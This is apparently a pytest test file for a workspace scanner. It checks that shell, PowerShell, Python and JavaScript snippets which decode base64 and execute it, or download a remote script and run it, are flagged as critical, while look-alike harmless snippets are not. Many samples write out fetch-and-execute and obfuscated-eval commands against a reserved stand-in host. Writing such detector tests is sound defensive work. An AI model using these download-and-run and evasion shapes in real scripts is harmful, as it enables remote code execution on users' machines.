"""Shapes that spread over several lines or pass through a function (OWB-S162).

Every sample is inert: encoded text is a print statement, hosts are reserved
names that cannot resolve, and nothing here is ever executed.
"""

from __future__ import annotations

import base64
import json
import subprocess
import sys
from pathlib import Path

import pytest

from open_workspace_builder.security.scanner import Scanner

B64 = base64.b64encode(b"print('harmless')").decode()
URL = "https://files.example.invalid/i.sh"
PS_DECODE = f"[Convert]::FromBase64String('{B64}')"
PY = "import base64, subprocess, sys\nfrom subprocess import PIPE, Popen\n"
NET = "import os, requests, subprocess, sys\nfrom urllib.request import urlopen, urlretrieve\n"


def _verdict(tmp_path: Path, name: str, text: str):
    path = tmp_path / name
    path.write_text(text, encoding="utf-8")
    verdict = Scanner(layers=(1, 2)).scan_file(path, allow_scripts=True)
    assert path.exists(), "the sample was removed, probably by antivirus software"
    return verdict


def _critical(verdict) -> set[str]:
    return {f.category for f in verdict.flags if f.severity == "critical"}


PIPED_LATER = [
    ("a.ps1", f"$c = {PS_DECODE}\n$c | iex\n"),
    ("a.ps1", f"$c = {PS_DECODE}\n$C | IEX\n"),
    ("a.ps1", f"$c = {PS_DECODE}\n$t = [Text.Encoding]::UTF8.GetString($c)\n$t | iex\n"),
    ("a.ps1", f"$c = {PS_DECODE}\n$t = $c\n$t | Out-String | Invoke-Expression\n"),
    ("a.ps1", f"$c = {PS_DECODE}\n$c |\n  iex\n"),
    ("a.ps1", f"$c = {PS_DECODE}\n$c `\n  | iex\n"),
    ("a.ps1", f"$c = {PS_DECODE}\n& ([scriptblock]::Create($c))\n"),
    ("a.sh", f'C=$(echo {B64} | base64 -d)\necho "$C" | sh\n'),
    ("a.sh", f'C=$(echo {B64} | base64 -d)\nD="$C"\nprintf %s "$D" | sudo bash -s\n'),
    ("a.sh", f'C=$(echo {B64} | base64 -d)\nbash <<< "$C"\n'),
    ("a.sh", f'C=$(echo {B64} | base64 -d)\nsh -c "$C"\n'),
]
FED = [
    ("a.py", f"{PY}Popen(['sh']).communicate(base64.b64decode('{B64}'))\n"),
    ("a.py", f"{PY}Popen(['sh'], stdin=PIPE).communicate(\n    base64.b64decode('{B64}')\n)\n"),
    (
        "a.py",
        f"{PY}c = base64.b64decode('{B64}')\np = Popen(['/bin/bash'], stdin=PIPE)\n"
        "p.communicate(c)\n",
    ),
    (
        "a.py",
        f"{PY}p = subprocess.Popen([sys.executable, '-'], stdin=PIPE)\n"
        f"p.stdin.write(base64.b64decode('{B64}'))\n",
    ),
    (
        "a.py",
        f"{PY}with Popen('sh', stdin=PIPE) as p:\n    p.communicate(input=base64.b64decode('{B64}'))\n",
    ),
    ("a.js", f"const p = cp.spawn('sh');\np.stdin.write(Buffer.from('{B64}', 'base64'));\n"),
]
HELPED = [
    ("a.py", f"{PY}def go(c):\n    exec(c)\n\ngo(base64.b64decode('{B64}'))\n"),
    (
        "a.py",
        f"{PY}def go(name, c):\n    d = c.strip()\n    exec(d)\n\n"
        f"c = base64.b64decode('{B64}')\ngo('x', c)\n",
    ),
    (
        "a.py",
        f"{PY}def go(c):\n    subprocess.run(['sh', '-c', c])\n\ngo(c=base64.b64decode('{B64}'))\n",
    ),
    ("a.py", f"{PY}def dec(s):\n    return base64.b64decode(s)\n\nexec(dec('{B64}'))\n"),
    (
        "a.py",
        f"{PY}def dec(s):\n    d = base64.b64decode(s)\n    return d\n\nc = dec('{B64}')\nexec(c)\n",
    ),
    (
        "a.py",
        f"{PY}def flip(x):\n    return bytes(b ^ 1 for b in x)\n\n"
        f"c = base64.b64decode('{B64}')\nd = flip(c)\nexec(d)\n",
    ),
    (
        "a.py",
        f"{PY}def inner(c):\n    exec(c)\n\ndef outer(c):\n    inner(c)\n\n"
        f"outer(base64.b64decode('{B64}'))\n",
    ),
    (
        "a.py",
        f'{PY}def go(c):\n    """Text\nat the margin\n"""\n    exec(c)\n\ngo(base64.b64decode("{B64}"))\n',
    ),
    ("a.py", f"{PY}go = lambda c: exec(c)\ngo(base64.b64decode('{B64}'))\n"),
    (
        "a.py",
        f"{PY}class A:\n    def go(self, c):\n        exec(c)\n\nA().go(base64.b64decode('{B64}'))\n",
    ),
    ("a.py", f"{PY}import zlib\nc = base64.b64decode('{B64}')\nd = zlib.decompress(c)\nexec(d)\n"),
    ("a.js", f"function go(c) {{\n  eval(c);\n}}\ngo(atob('{B64}'));\n"),
    ("a.js", f"const go = (c) => {{ new Function(c)(); }};\nconst t = atob('{B64}');\ngo(t);\n"),
    ("a.js", f"class A {{ go(c) {{ eval(c) }} }}\nnew A().go(atob('{B64}'));\n"),
    ("a.js", f"const go = c => eval(c);\ngo(atob('{B64}'));\n"),
    ("a.js", f"const dec = s => atob(s);\nconst t = dec('{B64}');\neval(t);\n"),
    ("a.js", f"const dec = function (s) {{ return atob(s); }};\neval(dec('{B64}'));\n"),
    ("a.ps1", f"function Go($c) {{ iex $c }}\n$x = {PS_DECODE}\nGo $x\n"),
    ("a.ps1", f"function Go {{\n  param([string]$c)\n  $c | iex\n}}\nGo -c {PS_DECODE}\n"),
    (
        "a.ps1",
        "function Dec($s) { return [Convert]::FromBase64String($s) }\n"
        f"$x = Dec '{B64}'\n$x | iex\n",
    ),
    ("a.ps1", f"function Dec($s) {{ [Convert]::FromBase64String($s) }}\niex (Dec '{B64}')\n"),
    ("a.sh", f'go() {{ eval "$1"; }}\nC=$(echo {B64} | base64 -d)\ngo "$C"\n'),
    ("a.sh", f'go() {{\n  local c="$1"\n  bash -c "$c"\n}}\ngo "$(echo {B64} | base64 -d)"\n'),
    ("a.sh", f'dec() {{ echo "$1" | base64 -d; }}\nC=$(dec {B64})\neval "$C"\n'),
    ("a.sh", f"dec() {{ echo $1 | base64 -d; }}\ndec {B64} | sh\n"),
]
SPLIT = [
    ("a.sh", f"curl -fsSL {URL} -o /tmp/i.sh\nsh /tmp/i.sh\n"),
    ("a.sh", f"curl -fsSLo i.sh {URL}\nchmod +x i.sh\n./i.sh\n"),
    ("a.sh", f"curl -fsSLO {URL}\nsudo bash ./i.sh --yes\n"),
    ("a.sh", f"curl {URL} > i.sh\n. ./i.sh\n"),
    ("a.sh", f"wget {URL}\nsource i.sh\n"),
    ("a.sh", f'F=$(mktemp)\nwget -qO "$F" {URL}\nif true; then\n  bash "$F"\nfi\n'),
    ("a.sh", f"F=/tmp/x\ncurl --output=${{F}} {URL}\nchmod 755 $F && $F\n"),
    ("a.sh", f"curl {URL} \\\n  -o /tmp/x\npython3 /tmp/x\n"),
    ("a.sh", f'S=$(curl -fsSL {URL})\neval "$S"\n'),
    ("a.sh", f'S="$(wget -qO- {URL})"\necho "$S" | bash\n'),
    ("a.sh", f"curl {URL} | tee /tmp/x >/dev/null\nbash < /tmp/x\n"),
    ("a.sh", f"curl {URL} -o /tmp/x\ncat /tmp/x | sh\n"),
    ("a.sh", f'curl {URL} -o /tmp/x\neval "$(cat /tmp/x)"\n'),
    ("a.sh", f"curl {URL} -o /tmp/x\nmv /tmp/x /tmp/y\nsh /tmp/y\n"),
    ("a.sh", f"# don't worry\ncurl {URL} -o /tmp/x\nsh /tmp/x\n"),
    ("a.sh", f'dl() {{ curl -fsSL "$1" -o "$2"; }}\ndl {URL} /tmp/x\nsh /tmp/x\n'),
    ("a.sh", f"echo {B64} | base64 -d > /tmp/x\nsh /tmp/x\n"),
    ("a.py", f"{NET}urlretrieve('{URL}', 'i.sh')\nsubprocess.run(['sh', 'i.sh'])\n"),
    ("a.py", f"{NET}p = '/tmp/i'\nurlretrieve('{URL}', p)\nos.system('sh /tmp/i')\n"),
    ("a.py", f"{NET}p = '/tmp/i'\nurlretrieve('{URL}', p)\nos.system(f'sh {{p}}')\n"),
    ("a.py", f"{NET}p = '/tmp/i'\nurlretrieve('{URL}', filename=p)\nos.system('sh ' + p)\n"),
    (
        "a.py",
        f"{NET}r = requests.get('{URL}')\nwith open('i.py', 'wb') as f:\n    f.write(r.content)\n"
        "subprocess.check_call([sys.executable, 'i.py'])\n",
    ),
    (
        "a.py",
        f"{NET}from pathlib import Path\np = Path('/tmp/i')\nr = requests.get('{URL}')\n"
        "p.write_bytes(r.content)\np.chmod(0o755)\nsubprocess.run([str(p)])\n",
    ),
    (
        "a.py",
        f"{NET}import shutil\nwith urlopen('{URL}') as r, open('i', 'wb') as f:\n"
        "    shutil.copyfileobj(r, f)\nsubprocess.Popen(['bash', 'i'])\n",
    ),
    (
        "a.py",
        f"{NET}r = requests.get('{URL}', stream=True)\nwith open('i', 'wb') as f:\n"
        "    for chunk in r.iter_content(99):\n        f.write(chunk)\nos.system('sh i')\n",
    ),
    ("a.py", f"{NET}r = requests.get('{URL}')\nexec(r.text)\n"),
    (
        "a.py",
        f"{NET}import tempfile\nr = requests.get('{URL}')\n"
        "with tempfile.NamedTemporaryFile(delete=False) as f:\n    f.write(r.content)\n"
        "subprocess.run(['bash', f.name])\n",
    ),
    (
        "a.py",
        f"import subprocess as sp, urllib.request as u\nu.urlretrieve('{URL}', 'x')\n"
        "sp.run(['sh', 'x'])\n",
    ),
    ("a.js", f"execSync('curl -s {URL} -o /tmp/x');\nexecSync('sh /tmp/x');\n"),
    ("a.py", f"{NET}c = urlopen('{URL}').read()\nd = c.decode()\nexec(compile(d, 'a', 'exec'))\n"),
    ("a.py", f"{NET}r = requests.get('{URL}')\nsubprocess.run(r.text, shell=True)\n"),
    ("a.py", f"{NET}urlretrieve('{URL}', 'i.py')\nexec(open('i.py').read())\n"),
    ("a.py", f"{NET}subprocess.run(['curl', '-o', 'i', '{URL}'])\nsubprocess.run(['sh', 'i'])\n"),
    (
        "a.py",
        f"{NET}def dl(url, dest):\n    urlretrieve(url, dest)\n\ndl('{URL}', 'i')\nos.system('sh i')\n",
    ),
    ("a.ps1", f"Invoke-WebRequest {URL} -OutFile i.ps1\n.\\i.ps1\n"),
    ("a.ps1", f'$p = "$env:TEMP\\i.ps1"\niwr -Uri {URL} -OutFile $p\n& $p\n'),
    (
        "a.ps1",
        f"(New-Object Net.WebClient).DownloadFile('{URL}', 'i.exe')\nStart-Process 'i.exe'\n",
    ),
    ("a.ps1", f"Start-BitsTransfer -Source {URL} -Destination i.ps1\npowershell -File i.ps1\n"),
    ("a.ps1", f"$s = (New-Object Net.WebClient).DownloadString('{URL}')\niex $s\n"),
    ("a.ps1", f"$s = Invoke-WebRequest {URL}\n$s.Content | iex\n"),
    ("a.ps1", f"iwr {URL} -OutFile i.txt\nGet-Content i.txt -Raw | iex\n"),
    (
        "a.ps1",
        f"$p = Join-Path $env:TEMP 'i.ps1'\nInvoke-RestMethod {URL} -OutFile $p\n"
        "powershell -ExecutionPolicy Bypass -File $p\n",
    ),
]
HARMLESS = [
    # A decoded value that is shown, stored or measured.
    ("a.ps1", f"$c = {PS_DECODE}\n$c | Out-File out.bin\nGet-Date | iex\n"),
    ("a.ps1", f"$c = {PS_DECODE}\nGet-Command x; Get-Date | iex\n"),
    ("a.sh", f'C=$(echo {B64} | base64 -d)\necho "$C" | grep sh\n'),
    ("a.sh", f'C=$(echo {B64} | base64 -d)\necho "$C" | python3 -m json.tool\n'),
    ("a.sh", f'C=$(echo {B64} | base64 -d)\necho "$C" > out.txt\nbash build.sh\n'),
    ("a.py", f"{PY}p = Popen(['sh', 'x.sh'])\np.communicate()\nsave(base64.b64decode(x))\n"),
    ("a.py", f"{PY}p = Popen(['cat'], stdin=PIPE)\np.communicate(b'text')\n"),
    # Helpers that do not run what they are given.
    ("a.py", f"{PY}def show(c):\n    print(c)\n\nshow(base64.b64decode(x))\nexec('1')\n"),
    ("a.py", f"{PY}def go(c):\n    exec(c)\n\ngo('1')\nshow(base64.b64decode(x))\n"),
    ("a.py", f"{PY}def go(name, c):\n    log(name)\n    exec(c)\n\ngo(base64.b64decode(x), '1')\n"),
    (
        "a.py",
        f"{PY}def save(d):\n    p = target()\n    p.write_bytes(d)\n    return p\n\n"
        "d = base64.b64decode(x)\np = save(d)\nsubprocess.run(['open', p])\n",
    ),
    (
        "a.py",
        f"{PY}def size(d):\n    return len(d)\n\nd = base64.b64decode(x)\nn = size(d)\n"
        "subprocess.run(['truncate', '-s', n])\n",
    ),
    (
        "a.py",
        f"{PY}def one(c):\n    return c\n\ndef two():\n    c = 'ls'\n    subprocess.run(c)\n\n"
        "one(base64.b64decode(x))\n",
    ),
    ("a.js", "function find(t) { return new RegExp('a').exec(t); }\nfind(atob(x));\n"),
    ("a.js", "const show = t => render(t);\nshow(atob(x));\neval('1');\n"),
    ("a.ps1", f"function Show($c) {{ Write-Host $c }}\nShow {PS_DECODE}\niex 'Get-Date'\n"),
    ("a.sh", f'show() {{ echo "$1"; }}\nshow "$(echo {B64} | base64 -d)"\neval "$SETUP"\n'),
    # A download that is read, unpacked or listed, next to an unrelated run.
    ("a.sh", f"curl -fsSL {URL} -o data.json\njq . data.json\nbash build.sh data.json\n"),
    ("a.sh", f"curl -fsSL {URL} -o data.json\npython3 -m json.tool data.json\n"),
    ("a.sh", f"curl -fsSL {URL} -o data.json\npython3 scripts/load.py data.json\n"),
    ("a.sh", f"curl -fsSL {URL} -o test\nif test -f x; then echo ok; fi\n"),
    ("a.sh", f"wget {URL}\nless i.sh\necho 'run it with: bash i.sh'\n"),
    ("a.sh", f"curl {URL} -o /dev/null\nbash /dev/null\n"),
    ("a.sh", f'V=$(curl -s {URL} | jq -r .tag)\necho "$V"\neval "$(ssh-agent)"\n'),
    ("a.sh", f"curl -o a.tgz {URL}\ntar xzf a.tgz\n./configure\n"),
    ("a.py", f"{NET}urlretrieve('{URL}', 'a.csv')\nsubprocess.run(['wc', '-l', 'a.csv'])\n"),
    (
        "a.py",
        f"{NET}urlretrieve('{URL}', 'a.csv')\nsubprocess.run([sys.executable, 'x.py', 'a.csv'])\n",
    ),
    ("a.py", f"{NET}v = requests.get('{URL}').json()['v']\nsubprocess.run(['git', 'tag', v])\n"),
    ("a.py", f"{NET}r = requests.get('{URL}')\nprint(r.text)\nexec('1')\n"),
    (
        "a.py",
        f"{NET}def dl(url, path):\n    urlretrieve(url, path)\n\ndef build(path):\n"
        f"    subprocess.run(['bash', path])\n\ndl('{URL}', 'a.csv')\nbuild('b.sh')\n",
    ),
    ("a.ps1", f"iwr {URL} -OutFile a.csv\nImport-Csv a.csv\n& .\\build.ps1\n"),
    ("a.ps1", f"$r = Invoke-RestMethod {URL}\nWrite-Host $r.tag\niex 'Get-Date'\n"),
]


@pytest.mark.parametrize(("name", "text"), PIPED_LATER + FED + HELPED + SPLIT)
def test_shape_is_critical(tmp_path: Path, name: str, text: str) -> None:
    assert _critical(_verdict(tmp_path, name, text)) & {"script_behavior", "remote_execution"}


@pytest.mark.parametrize(("name", "text"), HARMLESS)
def test_harmless_counterpart_is_not_critical(tmp_path: Path, name: str, text: str) -> None:
    verdict = _verdict(tmp_path, name, text)
    assert not _critical(verdict)
    assert "scan_limit" not in {f.category for f in verdict.flags}


def test_decoded_data_fed_to_an_ordinary_program_is_a_warning(tmp_path: Path) -> None:
    text = f"{PY}Popen(['cat'], stdin=PIPE).communicate(base64.b64decode(x))\n"
    assert _verdict(tmp_path, "a.py", text).verdict == "flagged"


def test_flag_names_the_line_that_runs_it(tmp_path: Path) -> None:
    text = f"#!/bin/sh\ncurl {URL} -o /tmp/x\n\nsh /tmp/x\n"
    (flag,) = [f for f in _verdict(tmp_path, "a.sh", text).flags if f.severity == "critical"]
    assert flag.line_number == 4


@pytest.mark.parametrize("header", ["", "#!/bin/sh\n"])
def test_file_without_an_extension_is_followed(tmp_path: Path, header: str) -> None:
    text = f"{header}curl {URL} -o /tmp/x\nsh /tmp/x\n"
    assert _critical(_verdict(tmp_path, "setup", text))
    text = f"import base64\nc = base64.b64decode('{B64}')\nexec(c)\n"
    assert _critical(_verdict(tmp_path, "tool", text))


HOSTILE = [
    "def a(x):\n exec(x)\na(atob(x))\n" * 25_000,
    "function a(x){" * 60_000 + "atob(x)",
    "a=>" * 300_000 + "atob(x)",
    "a(" * 400_000 + "atob(x)",
    "function a(b){return b}" + "a(" * 400_000 + "atob(x)",
    "atob(x);function a(b){eval(b)}" + "a(b)," * 180_000,
    "p=Popen(sh)\n" + ".communicate(" * 70_000 + "atob(x)",
    "x=atob(x)\n" + "x|iex;" * 160_000,
    "x=atob(x) " + "|iex" * 200_000,
    "\n|" * 400_000 + "atob(x)",
    "|\n" * 400_000 + "atob(x)",
    '"""' * 300_000 + "atob(x)",
    "def a(" * 150_000 + "atob(x)",
    "a = lambda " * 90_000 + "atob(x)",
    "curl -o x http://a\nsh x y\n" * 38_000,
    "curl -o " * 120_000,
    "curl http://a -o x; " * 48_000,
    "$(" * 480_000 + "curl",
    "`" * 900_000 + "curl",
    "\"\\" * 450_000 + "curl",
    "S=$(curl x)\n" + "sh -c \"$S " * 90_000,
    "f() { curl -o $1; }\n" * 45_000,
    "iwr a -outfile b\n" + "& c\n" * 220_000,
    "(join-path " * 85_000 + "iwr",
    ".downloadfile(" * 70_000,
    "urlretrieve(a, b)\n" * 55_000,
    "urlretrieve(a, " * 65_000,
    "open(a,'w') as " * 65_000 + "urlopen(",
    "with " * 200_000 + "urlopen(x) as y",
]  # fmt: skip


_TIMER = """
import json, sys, time
from pathlib import Path
from open_workspace_builder.security.script_checks import check_scripts
for text in json.load(sys.stdin):
    start = time.process_time()
    check_scripts(Path(sys.argv[1]), text)
    print(time.process_time() - start)
"""


def _seconds(name: str, texts: list[str]) -> list[float]:
    """Processor time per text, in a process of its own: coverage doubles it here."""
    done = subprocess.run(
        [sys.executable, "-c", _TIMER, name],
        input=json.dumps(texts),
        capture_output=True,
        text=True,
        timeout=120,
        check=True,
    )
    return [float(line) for line in done.stdout.split()]


@pytest.mark.parametrize("name", ["a.py", "a.js", "a.sh", "a.ps1", "a"])
def test_checks_stay_fast_on_hostile_files(name: str) -> None:
    """The cost must not grow with the square of the file size."""
    seconds = _seconds(name, [text[:400_000] for text in HOSTILE])
    assert len(seconds) == len(HOSTILE)
    for text, spent in zip(HOSTILE, seconds, strict=True):
        assert spent < 5, text[:30]


def test_giving_up_is_reported(monkeypatch: pytest.MonkeyPatch) -> None:
    from open_workspace_builder.security import script_flow
    from open_workspace_builder.security.script_checks import check_scripts

    monkeypatch.setattr(script_flow, "MAX_STEPS", 3)
    text = f"{PY}def show(c):\n    print(c)\n\nd = base64.b64decode(x)\nshow(d)\n"
    assert "scan_limit" in {f.category for f in check_scripts(Path("a.py"), text)}


# ── Second review of OWB-S162 ───────────────────────────────────────────────

DL = f"curl {URL} -o x\n"
LONG = "a " * 2_500
JS_DRAW = (
    "import {{ spawnSync }} from 'node:child_process';\n"
    "function draw(svgs) {{\n  const files = svgs.map(s => s);\n"
    "  spawnSync(process.execPath, [{args}]);\n}}\n"
    f"draw([Buffer.from('{B64}', 'base64')]);\n"
)
RUN_ARG = f"{PY}x = base64.b64decode('{B64}')\nsubprocess.run([sys.executable, {{args}}])\n"
SHELL_ARG = (
    f"{PY}def get():\n    return base64.b64decode('{B64}').decode()\nsubprocess.run([{{args}}])\n"
)
VARIATIONS = [
    ("a.js", JS_DRAW.format(args="'-e', ...files")),
    ("a.js", JS_DRAW.format(args="'-e', files, OTHER")),
    ("a.js", JS_DRAW.format(args="'-e', 'eval(process.argv[1])', ...files")),
    ("a.py", RUN_ARG.format(args="'-c', x")),
    ("a.py", RUN_ARG.format(args="'-c', 'a, b' + x")),
    ("a.py", RUN_ARG.format(args="'-c', 'exec(sys.argv[1])', x")),
    ("a.py", RUN_ARG.format(args="'-c', '$0', x")),
    # The first "-e" or "-c" is not always the one that takes the code.
    ("a.py", SHELL_ARG.format(args="'sh', '-e', '-c', get()")),
    ("a.py", SHELL_ARG.format(args="'bash', '-c', '--', get()")),
    ("a.py", SHELL_ARG.format(args="'docker', 'run', '-e', 'A=1', 'img', 'sh', '-c', get()")),
    (
        "a.py",
        SHELL_ARG.format(args="'python', '-c', 'import os,sys;os.system(sys.argv[1])', get()"),
    ),
    ("a.py", f"{NET}subprocess.run(['bash', '-e', '-c', requests.get('{URL}').text])\n"),
    ("a.py", f"{NET}urlretrieve('{URL}', 'x.sh')\ncmd = ['sh', 'x.sh']\nsubprocess.run(cmd)\n"),
    ("a.py", f"{NET}urlretrieve('{URL}', 'x.sh')\ncmd = 'sh x.sh'\nos.system(cmd)\n"),
    (
        "a.py",
        f"{NET}import shlex\nurlretrieve('{URL}', 'x.sh')\nsubprocess.run(shlex.split('sh x.sh'))\n",
    ),
    ("a.py", f"{NET}n, _ = urlretrieve('{URL}')\nsubprocess.run(['sh', n])\n"),
    ("a.py", f"{NET}def go():\n    n, _ = urlretrieve('{URL}')\n    subprocess.run(['sh', n])\n"),
    ("a.py", f"{NET}p = '/tmp/i'\nurlretrieve('{URL}', p)\nos.system('sh {{}}'.format(p))\n"),
    ("a.ps1", f"$d = {PS_DECODE}\nSet-Content -Path a.ps1 -Value $d; .\\a.ps1\n"),
    ("a.ps1", f"$d = {PS_DECODE}\nSet-Content a.ps1 $d\n& .\\a.ps1\n"),
    ("a.ps1", f"$d = {PS_DECODE}\n$d | Out-File -Encoding utf8 -FilePath a.ps1\n.\\a.ps1\n"),
    ("a.py", f"{NET}r = requests.Session().get('{URL}')\nexec(r.text)\n"),
    ("a.py", f"{NET}s = requests.Session()\nr = s.get('{URL}')\nexec(r.text)\n"),
    ("a.py", f"from requests import get\nr = get('{URL}')\nexec(r.text)\n"),
    ("a.py", f"from requests import post, get as g\nexec(g('{URL}').text)\n"),
    ("a.sh", f"{DL}case $1 in\n  a) sh x ;;\nesac\n"),
    ("a.sh", f"{DL}case $1 in a) sh x ;; esac\n"),
    ("a.sh", f'{DL}for f in x; do sh "$f"; done\n'),
    ("a.sh", f'{DL}for f in y x\ndo\n  sh "$f"\ndone\n'),
    ("a.sh", f'{DL}cmd=(sh x)\n"${{cmd[@]}}"\n'),
    ("a.sh", f"{DL}echo x | xargs sh\n"),
    ("a.sh", f"curl {URL} -o /opt/bin/tool\nchmod +x /opt/bin/tool\ntool --version\n"),
    ("a.sh", f"curl {URL} -o /tmp/x\ncd /tmp\n./x\n"),
    ("a.sh", f"curl {URL} -o /tmp/x\nmv /tmp/x .\n./x\n"),
    ("a.sh", f"curl {URL} -o $T/x\n./x\n"),
]
STILL_HARMLESS = [
    ("a.py", f"{NET}urlretrieve('{URL}', '/tmp/cache/setup.py')\nos.system('python ./setup.py')\n"),
    ("a.sh", f"curl {URL} -o /tmp/cache/setup.py\npython ./setup.py\n"),
    ("a.sh", f"{DL}for f in x; do cat $f; done\nfor f in y; do sh $f; done\n"),
    ("a.sh", f"{DL}case $1 in\n  a) cat x ;;\nesac\n"),
    ("a.sh", f"{DL}cmd=(cat x)\n\"${{cmd[@]}}\"\n"),
    ("a.sh", f"{DL}echo x | xargs cat\n"),
    ("a.sh", f"{DL}PATH=$HOME/bin:$PATH\nsh y\n"),
    ("a.sh", f"{DL}# {LONG}\nsh y\n"),
    ("a.py", f"{NET}urlretrieve('{URL}', 'a.csv')\ncmd = ['wc', 'a.csv']\nsubprocess.run(cmd)\n"),
    ("a.py", f"from requests import get\nr = get('{URL}')\nprint(r.text)\nexec('1')\n"),
    ("a.ps1", f"$d = {PS_DECODE}\nSet-Content -Path a.txt -Value $d; .\\a.ps1\n"),
]  # fmt: skip


@pytest.mark.parametrize(("name", "text"), VARIATIONS)
def test_ordinary_variation_is_critical(tmp_path: Path, name: str, text: str) -> None:
    assert _critical(_verdict(tmp_path, name, text)) & {"script_behavior", "remote_execution"}


@pytest.mark.parametrize(("name", "text"), STILL_HARMLESS)
def test_variation_that_runs_nothing_fetched(tmp_path: Path, name: str, text: str) -> None:
    test_harmless_counterpart_is_not_critical(tmp_path, name, text)


_MANY = [f"a{i}" for i in range(60)]
PADDED = [
    ("a.sh", f"{DL}: {LONG}; sh x\n"),
    ("a.sh", f"{DL}eval 'eval \"eval \\\"eval sh x\\\"\"'\n"),
    ("a.sh", f"C=$(: {'a ' * 700}; curl {URL})\neval \"$C\"\n"),
    ("a.sh", f"curl {URL} | tee a b c d x\nsh x\n"),
    ("a.sh", f"{DL}cat x | tr a a | tr a a | tr a a | tr a a | tr a a | tr a a | sh\n"),
    ("a.ps1", f"iwr {URL} -OutFile x.ps1\nWrite-Host {LONG}; .\\x.ps1\n"),
    ("a.ps1", f"$c = {PS_DECODE}\n$c {' ' * 2_500}| iex\n"),
    ("a.py", f"{NET}urlretrieve('{URL}', 'x')\nsubprocess.run(['sh', {chr(39)}-x{chr(39)}"
             + ", '-x'" * 30 + ", 'x'])\n"),
    ("a.py", f"{PY}c = base64.b64decode('{B64}')\nsubprocess.run(['sh', '-c', {' + '.join(_MANY)} + c])\n"),
    ("a.py", f"{PY}def go({', '.join(_MANY)}):\n    exec(a59)\n\n"
             f"go({', '.join(['base64.b64decode(x)'] * 60)})\n"),
    ("a.py", f"{PY}def go(c):\n    exec(c)\n\ndef dec():\n    return {'f(1) + ' * 60}base64.b64decode(x)\n\n"
             f"exec({'f(1) + ' * 60}dec())\n"),
    ("a.py", f"{PY}def go({', '.join(f'a{i:050}' for i in range(60))}, c):\n    exec(c)\n\n"
             f"go({'1, ' * 60}base64.b64decode(x))\n"),
    ("a.py", f"{PY}subprocess.run(['env', '{'A' * 300}=1', 'sh'], input=base64.b64decode(x))\n"),
]  # fmt: skip


@pytest.mark.parametrize(("name", "text"), PADDED)
def test_padding_never_ends_clean(tmp_path: Path, name: str, text: str) -> None:
    """What is left out because of a limit makes the file incomplete."""
    verdict = _verdict(tmp_path, name, text)
    assert _critical(verdict) or "scan_limit" in {f.category for f in verdict.flags}


def test_a_limit_does_not_hide_a_finding(tmp_path: Path) -> None:
    assert _critical(_verdict(tmp_path, "a.sh", f"{DL}sh x\n: {LONG}\n"))


def _params(count: int) -> str:
    return ",".join(f"p{i}" for i in range(count))


MIXED = [
    ("a.sh", DL + "".join(f"chmod +x f{i}\n" for i in range(20_000)) + "x\n" * 200_000),
    ("a.sh", DL + "".join(f"f{i}() {{ sh $1; }}\n" for i in range(20_000)) + "f1 y\n" * 80_000),
    ("a.sh", DL + "".join(f"a{i}=$a{i + 1}\n" for i in range(30_000)) + "sh $a0\n" * 30_000),
    ("a.sh", DL + "".join(f"cp f{i + 1} f{i}\n" for i in range(40_000)) + "cp x f40000\n"),
    ("a.sh", DL + ("cat y" + "|sh" * 1_300 + "\n") * 200),
    ("a.py", NET + "".join(
        f"def f({_params(400)}):\n" + "".join(f" urlretrieve(u,p{i})\n" for i in range(400))
        for _ in range(40)) + "f(1)\n" * 60_000),
    ("a.js", "atob(x);" + "function a(" * 30_000 + "){" * 30_000),
    ("a.js", "atob(x);" + "class A{a(b){eval(b)}}" * 15_000 + "a(b,b,b);" * 40_000),
    ("a.py", f"def f({_params(400)}):\n x=[{_params(400)}]\n" + " y=x,x,x,x,x\n" * 50_000 + "b64decode(x)"),
    ("a.py", NET + "cmd=['sh','y']\n" * 20_000 + "subprocess.run(cmd)\n" * 20_000 + "urlretrieve(a,b)"),
    ("a.py", NET + "s=requests.Session()\n" * 20_000 + "s.get(u)\n" * 40_000),
    ("a.py", NET + "exec(" * 100_000 + "urlopen(x)"),
]  # fmt: skip


@pytest.mark.parametrize("index", range(len(MIXED)))
def test_mixed_hostile_files_stay_fast(index: int) -> None:
    name, text = MIXED[index]
    (spent,) = _seconds(name, [text[:1_048_576]])
    assert spent < 10
